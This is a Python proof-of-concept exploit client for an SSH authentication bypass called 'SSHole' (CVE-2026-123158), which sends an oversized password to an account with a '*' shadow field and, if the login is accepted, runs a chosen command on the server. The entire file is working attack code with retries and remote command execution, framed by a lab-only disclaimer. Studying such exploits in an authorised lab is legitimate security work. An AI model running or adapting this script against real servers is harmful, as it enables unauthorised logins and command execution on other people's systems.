#!/usr/bin/env python3
"""
SSHole PoC client (CVE-2026-123158) — oversized-password login against the lab.

Sends a password of 257-1024 bytes to a target account whose /etc/shadow field
is "*". On a vulnerable server (musl libc, OpenSSH < 10.6p2, non-PAM path) the
borrowed-salt crypt() of that password returns "*", matches the "*" field, and
the login is accepted.

The long password is sent up to --attempts times (default 2): the bypass often
needs a second try, which is why the original PoC and leonjza/sshhole-lab both
send it twice. This is cleaned up from the circulating script — it captures
stdout AND stderr, closes the session, tells auth failure from transport error,
and never self-installs pip (use a virtualenv, see README).

FOR LOCAL, AUTHORISED, EDUCATIONAL USE ONLY. Point it at your own lab
(127.0.0.1) or a host you have written permission to test.

Usage:
    python sshole_poc.py --host 127.0.0.1 --port 8222 --user alpine --cmd id
"""
import argparse
import socket
import sys

try:
    import paramiko
except ModuleNotFoundError:
    sys.exit(
        "paramiko is not installed. Create a virtualenv and install it:\n"
        "    python -m venv .venv && . .venv/bin/activate   # Windows: .venv\\Scripts\\activate\n"
        "    pip install paramiko"
    )


def run(host: str, port: int, user: str, command: str, length: int, attempts: int) -> int:
    password = "A" * length
    try:
        sock = socket.create_connection((host, port), timeout=5)
    except OSError as exc:
        print(f"[!] could not connect to {host}:{port} — {exc}", file=sys.stderr)
        return 2

    transport = paramiko.Transport(sock)
    try:
        transport.start_client(timeout=5)

        authed = False
        for i in range(1, attempts + 1):
            try:
                transport.auth_password(user, password)
                authed = True
                break
            except paramiko.AuthenticationException:
                print(f"[.] attempt {i}/{attempts} rejected")

        if not authed:
            print(f"[-] auth rejected for {user!r} after {attempts} attempt(s) — "
                  "not vulnerable (the expected, safe result on a patched build)")
            return 1

        print(f"[+] authenticated as {user!r} with a {length}-char password — server accepted it")
        session = transport.open_session()
        session.settimeout(10)
        session.exec_command(command)
        stdout = session.makefile("r").read().decode(errors="replace").strip()
        stderr = session.makefile_stderr("r").read().decode(errors="replace").strip()
        status = session.recv_exit_status()
        session.close()

        print(f"[+] `{command}` exit={status}")
        if stdout:
            print("--- stdout ---\n" + stdout)
        if stderr:
            print("--- stderr ---\n" + stderr)
        return 0
    except paramiko.SSHException as exc:
        print(f"[!] SSH transport error: {exc}", file=sys.stderr)
        return 2
    finally:
        transport.close()


def main() -> int:
    p = argparse.ArgumentParser(description="SSHole oversized-password PoC (lab use only).")
    p.add_argument("--host", default="127.0.0.1")
    p.add_argument("--port", type=int, default=8222)
    p.add_argument("--user", default="alpine", help="target account (shadow field is '*')")
    p.add_argument("--cmd", default="id", help="command to run on success")
    p.add_argument("--length", type=int, default=300, help="password length (257-1024 triggers the bug)")
    p.add_argument("--attempts", type=int, default=2, help="how many times to send the long password")
    args = p.parse_args()
    if not 257 <= args.length <= 1024:
        print(f"[!] note: --length {args.length} is outside the vulnerable 257-1024 byte window", file=sys.stderr)
    return run(args.host, args.port, args.user, args.cmd, args.length, args.attempts)


if __name__ == "__main__":
    raise SystemExit(main())
